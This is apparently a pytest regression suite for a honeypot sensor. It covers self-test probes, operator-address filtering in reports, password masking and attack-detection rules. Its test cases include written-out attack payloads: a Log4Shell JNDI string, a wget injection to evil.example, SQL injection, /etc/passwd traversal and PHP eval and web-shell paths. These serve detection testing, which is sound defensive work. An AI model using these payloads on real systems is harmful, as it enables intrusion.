"""Regressions found by the review of the release branch."""

from __future__ import annotations

import gzip
import json
import os
import pathlib
import time

import pytest

from honeypot import identity_filter, restore, rules
from honeypot.identity_filter import IdentityFilter
from honeypot.masking import Masker
from honeypot.persona import _CERT_NAMES
from tests.test_app import app, login_session, req, rows  # noqa: F401
from tests.test_selftest_report import NOW, SENSOR, VALUES, flow_line, row, rp, st, validate  # noqa: F401

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
RULES = rules.load()
M = Masker(b"k" * 32)
PW = "Tr0ub4dor-9x"


# -- self-test ------------------------------------------------------------------

def test_installer_closes_every_port_but_the_two():
    text = pathlib.Path(os.path.join(ROOT, "deploy", "install.sh")).read_text(encoding="utf-8")
    assert "sshd.service" in text and "sshd.socket" in text and "LLMNR=no" in text


def test_ports_are_looked_at_again():
    text = pathlib.Path(os.path.join(ROOT, "honeypot", "server.py")).read_text(encoding="utf-8")
    assert 'add_job("ports", selfcheck.HOUR_S, self.selfcheck.ports)' in text


@pytest.mark.parametrize("hour", [1, 10, 18, 23])
def test_selftest_reads_the_last_hour_of_a_busy_day(st, monkeypatch, hour):  # noqa: F811
    day = time.time() // 86400 * 86400
    now = day + hour * 3600 + 1800
    keys = []
    for i in range(int(now - day) // 300):
        t = time.strftime("%Y%m%dT%H%M%S", time.gmtime(day + i * 300))
        d = time.strftime("%Y/%m/%d", time.gmtime(day))
        keys += [f"captures/i-test/{d}/{k}_{t}Z_{i:08x}.m1.jsonl.gz" for k in ("connections", "requests")]
    for i in range(int(now - day) // 60):
        t = time.strftime("%Y%m%dT%H%M", time.gmtime(day + i * 60))
        keys.append("cygne-app-logs/AWSLogs/000000000000/CloudTrail/eu-north-1/{}/000000000000_CloudTrail_eu-north-1_{}Z_{}"
                    ".json.gz".format(d, t, "a" * 16))
    keys.sort()

    def listing(Bucket, Prefix, StartAfter="", ContinuationToken="", MaxKeys=1000):
        got = [k for k in keys if k.startswith(Prefix) and k > (ContinuationToken or StartAfter)]
        out = {"Contents": [{"Key": k} for k in got[:MaxKeys]]}
        if len(got) > MaxKeys:
            out["NextContinuationToken"] = got[MaxKeys - 1]
        return out
    monkeypatch.setattr(st.s3, "list_objects_v2", listing)
    read = []
    monkeypatch.setattr(st, "_read", lambda k: read.append(k) or b"")
    monkeypatch.setattr(st, "_now", lambda: now)
    st.check_records({"at": now - 3600, "probes": [{"name": "x", "marker": "m", "password": "p", "rule": "r"}]}, [])
    assert [k for k in keys if "requests_" in k][-1] in read and [k for k in keys if "CloudTrail" in k][-1] in read
    assert len(read) < 100  # and nothing older than the probes


def test_forged_packets_do_not_fail_the_egress_check(st):  # noqa: F811
    now = time.time()
    at = now - 7200
    t = time.gmtime(at + 600)
    reply = flow_line("ACCEPT", at).replace(" 40000 443 ", " 80 443 ")
    st.s3.bucket.put(
        "AWSLogs/000000000000/vpcflowlogs/eu-north-1/{}/000000000000_vpcflowlogs_eu-north-1_fl-1_{}Z_a.log.gz".format(
            time.strftime("%Y/%m/%d", t), time.strftime("%Y%m%dT%H%M", t)
        ),
        gzip.compress((reply + "\n" + flow_line("REJECT", at)).encode()),
    )
    bad, state = [], {}
    st.check_flow_logs(state, at, now, bad)
    assert bad == [] and state["egress_seen"] == at


def test_probes_use_a_current_tls_version(st, app, monkeypatch):  # noqa: F811
    import ssl
    made = []
    real = ssl.create_default_context

    def permissive(*a, **k):  # a Python whose default still allows TLS 1.0
        ctx = real(*a, **k)
        ctx.minimum_version = ssl.TLSVersion.MINIMUM_SUPPORTED
        made.append(ctx)
        return ctx

    monkeypatch.setattr(st.ssl, "create_default_context", permissive)
    assert st.send("127.0.0.1", st.PROBES[1], "m" * 32, "") == 404
    assert made[0].minimum_version == ssl.TLSVersion.TLSv1_2


def test_an_old_pass_does_not_last(app):  # noqa: F811
    sc = app.selfcheck
    sc.own = {}
    now = time.time()
    sc.result = {"state": "passed", "at": now, "failures": 0, "last_pass": now}
    assert not sc.unverified
    sc.result = {"state": "passed", "at": now - 4 * 3600, "failures": 0, "last_pass": now - 4 * 3600}
    assert sc.unverified
    sc.result = {}
    assert not sc.unverified  # just started
    app.started = now - 4 * 3600
    assert sc.unverified


# -- reports -------------------------------------------------------------------------

def test_records_without_a_passed_selftest_stay(rp):  # noqa: F811
    rp.put([row(path="/x", query="f=../../etc/passwd", last_pass=None)])
    rp.handler({}, None)
    assert rp.reports() == []


def test_the_operator_is_not_reported(rp):  # noqa: F811
    rp.status(operators=["8.8.4.4"])
    rp.put([row(path="/login"), row(path="/login", method="POST", attempted_user="op"),
            row(path="/x", query="f=../../etc/passwd"), row(path="/x", query="f=../../etc/passwd", src_ip="9.9.9.9")])
    rp.put([{"ts": NOW - 50, "listener": "http", "src_ip": "8.8.4.4", "src_port": 1, "kind": "idle"}], "connections")
    rp.handler({}, None)
    rp.clock[0] = NOW + 7200
    rp.handler({}, None)
    assert "8.8.4.4" not in json.dumps(rp.reports()) and "9.9.9.9" in json.dumps(rp.reports())


def test_counts_of_an_address_that_turns_out_to_be_the_operator(rp):  # noqa: F811
    rp.put([row(path="/login")])
    rp.handler({}, None)
    rp.status(operators=["8.8.4.4"])
    rp.clock[0] = NOW + 7200
    rp.handler({}, None)
    assert rp.reports() == []


def test_waits_until_the_sensor_has_named_its_operators(rp):  # noqa: F811
    rp.status(at=NOW - 300)
    rp.put([row(path="/x", query="f=../../etc/passwd")])
    rp.handler({}, None)
    assert rp.reports() == []
    rp.status(at=NOW)
    rp.handler({}, None)
    assert len(rp.reports()) == 1


def test_a_mistyped_operator_sign_in_is_held(app, operator_secret):  # noqa: F811
    login_session(app, "wrong-password-1")
    login_session(app, "wrong-password-1", username="admin")
    posts = [r for r in rows(app) if r["method"] == "POST"]
    monkey = [r["attempted_user"] == app.auth.username for r in posts]
    assert monkey == [True, False]
    assert "operator_name" in posts[0]["held"] and "operator_name" not in (posts[1]["held"] or "")


def test_status_names_the_operator_addresses(app, monkeypatch):  # noqa: F811
    monkeypatch.setattr(app.store, "operator_ips", lambda: {"8.8.4.4"})
    app.selfcheck.write_status()
    assert json.loads(app.bucket.get(f"status/{app.cfg.instance_id}.json")[0])["operators"] == ["8.8.4.4"]


def test_over_the_quota_everything_is_still_counted(rp):  # noqa: F811
    rp.put([row(ts=NOW - 60 + i / 1000, path="/x", query=f"f=../../etc/passwd&i={i}") for i in range(500)]
           + [row(path="/x", query="f=../../etc/passwd", src_ip="9.9.9.9"), row(path="/", src_ip="1.0.0.1")])
    rp.handler({}, None)
    rp.clock[0] = NOW + 7200
    rp.handler({}, None)
    obs = [o for d in rp.reports() for o in d["observations"]]
    for d in rp.reports():
        validate(d)
    one = [o for o in obs if o["type"] == "exploit"]
    assert "9.9.9.9" in {o["source_ip"] for o in one} and len(one) <= 200
    counted = sum(o["count"] for o in obs if o["type"] == "connections")
    assert len(one) + counted == 502


def test_many_sources_are_spread_over_several_reports(rp):  # noqa: F811
    rp.put([row(path="/", src_ip=f"9.9.{i // 250}.{i % 250 + 1}") for i in range(450)])
    rp.handler({}, None)
    rp.clock[0] = NOW + 7200
    for _ in range(3):
        rp.handler({}, None)
    for d in rp.reports():
        validate(d)
    assert sum(len(d["observations"]) for d in rp.reports()) == 450


def test_an_address_across_the_cut_does_not_leak(rp):  # noqa: F811
    for pad in range(1000, 1024):
        rp.put([row(path="/x", query="f=../../etc/passwd&" + "a" * (pad - 19) + "203.0.113.77")])
    rp.handler({}, None)
    for o in rp.reports()[0]["observations"]:
        assert "203.0" not in o["query"] and len(o["query"]) <= 1024


def test_generic_names_do_not_rewrite_evidence():
    assert set(_CERT_NAMES) <= identity_filter.GENERIC_NAMES
    f = IdentityFilter(VALUES + list(_CERT_NAMES) + ["honeypot"], SENSOR)
    for s in ("http://evilhost.example/ghost.sh", "/server-status", "gateway.default.internal", "http://localhost/"):
        assert f.text(s) == s and not f.leaks(s)


@pytest.mark.parametrize("form", ["203.0.29005", "203.29005", "0313.0.113.0115", "0xcb.0.0161.77", "203.0.113.077"])
def test_every_way_to_write_the_address(form):
    f = IdentityFilter(VALUES, SENSOR)
    assert f.leaks(f"http://{form}/x")
    out = f.text(f"http://{form}/x")
    assert form not in out and not f.leaks(out)


# -- masking ----------------------------------------------------------------------------

@pytest.mark.parametrize("name", ["psd", "userpass", "loginpass", "adminpass", "dbpass", "wlan_psk", "upw", "pword"])
def test_more_password_fields(name):
    m = M.request("/a", f"username=x&{name}={PW}", [["Cookie", f"{name}={PW}"]], f"{name}={PW}".encode())
    assert PW not in m.query + str(m.headers) + m.body.decode()
    assert PW not in M.request(body=json.dumps({name: PW}).encode()).body.decode()


@pytest.mark.parametrize("body", [
    json.dumps({"method": "user.login", "params": ["admin", PW]}),
    json.dumps({"method": "personal_unlockAccount", "params": ["0xabc", PW, 30]}),
    f"echo root:{PW}|chpasswd", f"cmd=echo 'root:{PW}' | sudo chpasswd", f"echo -e \"{PW}\\n{PW}\" | passwd root",
    f"*2\r\n$4\r\nAUTH\r\n${len(PW)}\r\n{PW}\r\n",
    json.dumps({"a": __import__("base64").b64encode(f"admin:{PW}".encode()).decode()}),
])
def test_passwords_by_position(body):
    out = M.request(body=body.encode()).body.decode()
    assert PW not in out and __import__("base64").b64encode(f"admin:{PW}".encode()).decode() not in out
    if "admin" in body and "params" in body:
        assert "admin" in out


def test_ordinary_calls_are_kept():
    for body in (b'{"method":"eth_getBalance","params":["0x407d73d8a49eeb85","latest"]}', b"compass=north&bypass=1",
                 b'{"u":"aHR0cDovL2V2aWwuZXhhbXBsZS94"}'):
        assert M.request(body=body).body == body


@pytest.mark.parametrize("payload,rule", [
    ("${jndi:ldap://evil.example/a}", "HP-0001"), ("1' union select 1,2", "HP-0112"),
    (";wget http://evil.example/x", "HP-0111"),
])
def test_an_attack_in_a_password_field_is_still_seen(payload, rule):
    from urllib.parse import quote_plus
    for kw in ({"headers": [["Authorization", payload]]}, {"headers": [["X-Auth-Token", payload]]},
               {"body": ("password=" + quote_plus(PW + payload)).encode()}, {"query": "key=" + quote_plus(payload)}):
        m = M.request(**kw)
        r = {
            "method": "GET",
            "path": "/",
            "query": m.query,
            "headers_json": json.dumps(m.headers),
            "body_sample": m.body,
        }
        assert rule in [x["id"] for x in RULES.match(r)], (kw, m.query, m.headers, m.body)
        assert PW not in m.body.decode()


@pytest.mark.parametrize("pw", ["P@$$w0rd;1", "a`b", "it's-me-1", "x${y}z", "a|b&c", "50%$(x"])
def test_passwords_with_symbols_are_still_masked(pw):
    from urllib.parse import quote_plus

    assert (
        M.request(body=("password=" + quote_plus(pw)).encode()).body.decode().startswith(f"password=masked:{len(pw)}:")
    )


# -- the site ---------------------------------------------------------------------------

@pytest.mark.parametrize("method", ["GET", "HEAD", "POST", "PUT", "DELETE", "OPTIONS", "FOO"])
def test_console_answers_like_any_missing_page(app, method):  # noqa: F811
    for tls in (False, True):
        a, b = req(app, method, "/console/x", tls=tls), req(app, method, "/nothing/x", tls=tls)
        strip = lambda r: (r[0].status, [h for h in r[0].getheaders() if h[0] != "Date"], r[1])  # noqa: E731
        assert strip(a) == strip(b)


# -- rules --------------------------------------------------------------------------------

def ids(**kw):
    return [x["id"] for x in RULES.match(row(**kw))]


def test_ordinary_traffic_is_not_an_attack():
    assert "HP-0111" not in ids(headers=[("Host", "a"), ("Accept-Language", "id"), ("Accept", "*/*")])
    assert "HP-0111" not in ids(headers=[("Host", "a"), ("Accept-Language", "id;q=0.9")])
    assert "HP-0111" not in ids(query="a=1&id")
    assert "HP-0122" not in ids(path="/minify.php")
    assert "HP-0112" not in ids(query="q=how+to+sleep+(better)")
    assert "HP-0116" not in ids(query="q=medieval+eval+(test)")
    assert "HP-0120" not in ids(method="POST", path="/xmlrpc.php", body=b"<methodName>pingback.ping</methodName>")


def test_the_attacks_themselves_still_match():
    assert "HP-0111" in ids(query="cmd=;id") and "HP-0111" in ids(query="a=1%26%26wget+http://x")
    assert "HP-0111" in ids(query="a=1%26wget+http://x")
    assert "HP-0122" in ids(path="/wso.php")
    assert "HP-0112" in ids(query="id=1+and+sleep(5)") and "HP-0116" in ids(body=b"x=eval($_POST[1]);")
    assert "HP-0120" in ids(method="POST", path="/xmlrpc.php",
                            body=b"<methodCall><methodName>wp.getUsersBlogs</methodName></methodCall>")


# -- history ------------------------------------------------------------------------------

def test_restore_follows_a_file_the_cleaner_replaced(tmp_path, monkeypatch):
    from honeypot.server import LocalBucket
    from honeypot.store import Store, export_lines
    now = time.time()
    b = LocalBucket(str(tmp_path / "b"))
    t = time.gmtime(now - 60)
    old = "captures/i-1/{}/requests_{}Z_{:08x}.jsonl.gz".format(
        time.strftime("%Y/%m/%d", t), time.strftime("%Y%m%dT%H%M%S", t), 1
    )
    data = gzip.compress(("\n".join(export_lines([row(ts=now - 60)], "requests")) + "\n").encode())
    b.put(restore.masked_key(old), data)
    monkeypatch.setattr(restore, "_candidates", lambda *a: [("x", "requests", old)])
    s = Store(str(tmp_path / "x.db"))
    try:
        assert restore.restore_history(s, b, 86400, 100, now) == 1
        assert s.get_meta("restored:" + restore.masked_key(old)) is not None
        b2 = LocalBucket(str(tmp_path / "empty"))
        os.makedirs(tmp_path / "empty", exist_ok=True)
        gone = old.replace("00000001", "00000002")
        monkeypatch.setattr(restore, "_candidates", lambda *a: [("x", "requests", gone)])
        restore.restore_history(s, b2, 86400, 100, now)
        assert s.get_meta("restored:" + gone) is None
    finally:
        s.close()
